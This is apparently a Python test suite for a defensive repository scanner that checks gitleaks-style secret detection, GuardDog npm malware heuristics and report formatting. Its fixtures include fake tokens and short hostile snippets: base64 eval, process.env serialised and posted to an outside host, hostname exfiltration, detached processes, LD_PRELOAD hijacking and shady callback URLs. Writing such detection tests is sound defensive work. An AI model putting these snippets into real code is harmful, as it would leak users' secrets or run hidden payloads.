"""Vuln agent: gitleaks rule port, GuardDog npm heuristics, severity/CWE mapping, AppSec summary. Offline."""

import json
import time
import unittest
from pathlib import Path

from bluedesk.skills import vuln_guarddog, vuln_secrets
from bluedesk.skills.repo_scan import format_repo_report, scan_files

REPOS = Path(__file__).resolve().parent / "fixtures" / "repos"


def load(name: str) -> dict[str, str]:
    root = REPOS / name
    return {str(p.relative_to(root)): p.read_text() for p in root.rglob("*") if p.is_file()}


# Token-shaped values are assembled at runtime so no secret-like literal is committed.
GH = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
STRIPE = "sk_live_" + "4eC39HqLyjWDarjtT1zdp7dc"
AKIA = "AKIA" + "Z7QWERTY5UIOP3HJ"
GENERIC = "a8F3kd92" + "LmQ0xZ7pT4vW"
GITLAB = "glpat-" + "Xy12Ab34Cd56Ef78Gh90"


class GitleaksPortTest(unittest.TestCase):
    def test_rules_loaded(self):
        self.assertGreaterEqual(vuln_secrets.RULE_COUNT, 200)
        self.assertEqual(vuln_secrets.SKIPPED_COUNT, 1)  # pkcs12-file is path-only

    def test_detects_and_redacts(self):
        src = "\n".join([
            f'const gh = "{GH}";',
            f'const k = "{AKIA}";',
            f'api_key = "{GENERIC}"',
            f'const stripe = "{STRIPE}";',
        ])
        hits = {h.rule_id: h for h in vuln_secrets.scan_secrets("src/app.js", src)}
        self.assertEqual({"github-pat", "aws-access-token", "generic-api-key", "stripe-access-token"}, set(hits))
        self.assertEqual(hits["github-pat"].line, 1)
        self.assertEqual(hits["github-pat"].redacted, "ghp_***")
        self.assertEqual(hits["github-pat"].severity, "critical")
        self.assertEqual(hits["generic-api-key"].severity, "medium")
        self.assertEqual(hits["aws-access-token"].cwe, "CWE-798")

    def test_mid_pattern_flag_converted(self):
        hits = vuln_secrets.scan_secrets("cfg.js", 'const s = "p8e-' + "Ab12Cd34Ef56Gh78Ij90Kl12Mn34Op56" + '"\n')
        self.assertIn("adobe-client-secret", {h.rule_id for h in hits})

    def test_allowlists(self):
        src = f'const gh = "{GH}";\n'
        self.assertEqual(vuln_secrets.scan_secrets("tests/fixtures/app.js", src), [])
        self.assertEqual(vuln_secrets.scan_secrets("src/app.test.js", src), [])
        self.assertEqual(vuln_secrets.scan_secrets("package-lock.json", src), [])
        self.assertEqual(vuln_secrets.scan_secrets(".env.example", src), [])
        self.assertEqual(vuln_secrets.scan_secrets("src/a.js", 'k = "AKIAIOSFODNN7EXAMPLE"\n'), [])
        self.assertEqual(vuln_secrets.scan_secrets("src/a.js", 'api_key = "your_api_key_here_1234"\n'), [])
        self.assertEqual(vuln_secrets.scan_secrets("src/a.js", 'token = "xxxxxxxxxxxxxxxx1"\n'), [])

    def test_generic_needs_digit_and_entropy(self):
        self.assertEqual(vuln_secrets.scan_secrets("a.js", 'secret = "aaaaaaaaaaaaaaaa"\n'), [])
        self.assertEqual(vuln_secrets.scan_secrets("a.js", 'secret = "HelloWorldFooBar"\n'), [])

    def test_wired_into_repo_scan_without_leaking(self):
        files = {"server/ci.js": f'const tok = "{GITLAB}";\n', "README.md": "hi"}
        report = scan_files(files, online=False)
        hit = next(f for f in report.findings if f.rule_id == "gitlab-pat")
        self.assertEqual((hit.file, hit.line, hit.category, hit.cwe), ("server/ci.js", 1, "secret", "CWE-798"))
        self.assertIn("glpa***", hit.title)
        self.assertEqual(hit.source, "gitleaks gitlab-pat")
        text = format_repo_report(report)
        self.assertNotIn(GITLAB[6:], text)
        self.assertIn("gitleaks: 221 rules, 1 hits", text)
        self.assertEqual(report.verdict, "SUSPICIOUS")


class GuardDogSourceTest(unittest.TestCase):
    def ids(self, src, path="index.js"):
        return {h.rule_id for h in vuln_guarddog.scan_source(path, src)}

    def test_exec_base64(self):
        self.assertIn("npm-exec-base64", self.ids("eval(Buffer.from(p, 'base64').toString());"))
        self.assertIn("npm-exec-base64", self.ids("const s = atob(blob);\nfoo();\neval(s);"))
        self.assertIn("npm-exec-base64", self.ids("const f = new Function('x', body);\nf(atob(x));"))
        self.assertNotIn("npm-exec-base64", self.ids("const s = atob(blob);\nconsole.log(s);"))

    def test_obfuscation(self):
        self.assertIn("npm-obfuscation", self.ids("while (!![]) { try { x(); } catch(e) {} }"))
        self.assertIn("npm-obfuscation", self.ids("function _0x3a2b(a, b) { return a; }"))
        self.assertIn("npm-obfuscation", self.ids("eval(function(p,a,c,k,e,d){return p}('x',1,1,'x'.split('|'),0,{}))"))
        self.assertIn("npm-obfuscation", self.ids("function d(s){return String.fromCharCode(s)}\nd('abc');"))
        self.assertEqual(self.ids("const a = [1, 2];\nfor (const x of a) console.log(x);"), set())

    def test_serialize_environment(self):
        for src in ("JSON.stringify(process.env)", "JSON.stringify(process['env'])", 'JSON.stringify(process["env"])'):
            self.assertIn("npm-serialize-environment", self.ids(src), src)

    def test_silent_process_execution(self):
        src = ("const cp = require('child_process');\n"
               "cp.spawn('node', ['x.js'],\n  { detached: true, stdio: 'ignore' }).unref();")
        hits = vuln_guarddog.scan_source("index.js", src)
        hit = next(h for h in hits if h.rule_id == "npm-silent-process-execution")
        self.assertEqual((hit.line, hit.cwe, hit.severity), (2, "CWE-78", "high"))
        self.assertNotIn("npm-silent-process-execution", self.ids(src.replace("child_process", "events")))

    def test_steganography(self):
        src = "const img = fs.readFileSync('logo.png');\nconst data = Buffer.from(img.slice(100));\neval(data.toString());"
        self.assertIn("npm-steganography", self.ids(src))

    def test_dll_hijacking(self):
        self.assertIn("npm-dll-hijacking", self.ids("exec('rundll32 C:\\\\temp\\\\x.dll,Run');"))
        self.assertIn("npm-dll-hijacking", self.ids("const env = { LD_PRELOAD: '/tmp/x.so' }; spawn('LD_PRELOAD=/tmp/x.so ls');"))
        self.assertIn("npm-dll-hijacking", self.ids("k32.WriteProcessMemory(h, addr, buf);"))
        self.assertNotIn("npm-dll-hijacking", self.ids("// run regsvr32 foo.dll\nconst a = 1;"))

    def test_exfiltrate(self):
        src = "const https = require('https');\nconst data = JSON.stringify({h: os.hostname()});\nhttps.request(url).write(data);"
        self.assertIn("npm-exfiltrate-sensitive-data", self.ids(src))
        src2 = "const axios = require('axios');\naxios.post('https://x.invalid', process.env);"
        self.assertIn("npm-exfiltrate-sensitive-data", self.ids(src2))
        benign = "const axios = require('axios');\naxios.get(process.env.API_URL);"
        self.assertNotIn("npm-exfiltrate-sensitive-data", self.ids(benign))

    def test_api_obfuscation(self):
        self.assertIn("npm-api-obfuscation", self.ids("cp['exec']('whoami');"))
        self.assertIn("npm-api-obfuscation", self.ids("Reflect.get(cp, 'spawn')('sh');"))
        self.assertNotIn("npm-api-obfuscation", self.ids("handlers[name]();"))

    def test_shady_links(self):
        self.assertIn("shady-links", self.ids("fetch('https://abc.ngrok.io/x')"))
        self.assertIn("shady-links", self.ids("const u = 'http://45.61.1.2:1224/pdown';"))
        self.assertIn("shady-links", self.ids("const u = 'https://evil.xyz/a';"))
        self.assertIn("shady-links", self.ids('{"url": "https://api.telegram.org/bot1/sendMessage"}', "cfg.json"))
        self.assertEqual(self.ids("const u = 'http://127.0.0.1:3000';\nconst d = 'https://8.8.8.8';"), set())
        self.assertEqual(self.ids("// see https://bit.ly/abc"), set())
        self.assertEqual(self.ids("fetch('https://abc.ngrok.io/x')", "test/api.js"), set())


class GuardDogMetadataTest(unittest.TestCase):
    def ids(self, pkg, readme=True):
        return {h.rule_id: h for h in vuln_guarddog.scan_package_json("package.json", json.dumps(pkg, indent=2), readme)}

    def test_install_script_allowlist(self):
        self.assertIn("npm-install-script", self.ids({"scripts": {"postinstall": "node setup.js"}}))
        self.assertNotIn("npm-install-script", self.ids({"scripts": {"postinstall": "husky install"}}))
        self.assertNotIn("npm-install-script", self.ids({"scripts": {"prepare": "node x.js"}}))

    def test_typosquatting(self):
        hit = self.ids({"name": "expresss"})["typosquatting"]
        self.assertIn("express", hit.title)
        self.assertNotIn("typosquatting", self.ids({"name": "express"}))
        self.assertIn("typosquatting", self.ids({"name": "parser-body"}))  # hyphen permutation of body-parser

    def test_direct_url_and_empty_information(self):
        found = self.ids({"name": "app", "dependencies": {"a": "git+https://x.invalid/a.git", "b": "user/repo", "c": "^1.0.0"}},
                         readme=False)
        self.assertIn("direct_url_dependency", found)
        self.assertIn("empty_information", found)
        self.assertNotIn("empty_information", self.ids({"name": "app", "description": "An app"}, readme=False))


class ReportTest(unittest.TestCase):
    def test_summary_footer_and_cwe(self):
        report = scan_files(load("contagious_interview"), online=False)
        self.assertEqual(report.verdict, "MALICIOUS")
        text = format_repo_report(report)
        self.assertIn("- AppSec summary: gitleaks: ", text)
        self.assertIn("GuardDog: 13 heuristics", text)
        self.assertIn("OSV: ", text)
        self.assertIn("Checked by: gitleaks (", text)
        self.assertIn("BlueDesk lure rules.", text)
        self.assertIn("(CWE-829, MITRE T1204.002", text)
        self.assertLessEqual(len(text), 3500)
        self.assertLessEqual(len(format_repo_report(report, "short")), 900)
        for f in report.findings:
            self.assertIn(f.severity, ("critical", "high", "medium", "low"))

    def test_clean_stays_clean(self):
        report = scan_files(load("clean_app"), online=False)
        self.assertEqual((report.verdict, report.findings), ("CLEAN", []))

    def test_performance_100_files(self):
        files = {}
        body = "\n".join(
            f"const v{i} = require('./mod{i}');\nfunction f{i}(a, b) {{ return a + b + {i}; }}\n"
            f"const url{i} = process.env.API_URL + '/v1/items/{i}';\nmodule.exports.f{i} = f{i};"
            for i in range(60)
        )
        for i in range(100):
            files[f"src/module{i}.js"] = body
        files["package.json"] = json.dumps({"name": "perf-app", "description": "x", "dependencies": {"express": "^4.0.0"}})
        start = time.monotonic()
        report = scan_files(files, online=False)
        self.assertLess(time.monotonic() - start, 5.0)
        self.assertEqual(report.files_scanned, 101)


if __name__ == "__main__":
    unittest.main()
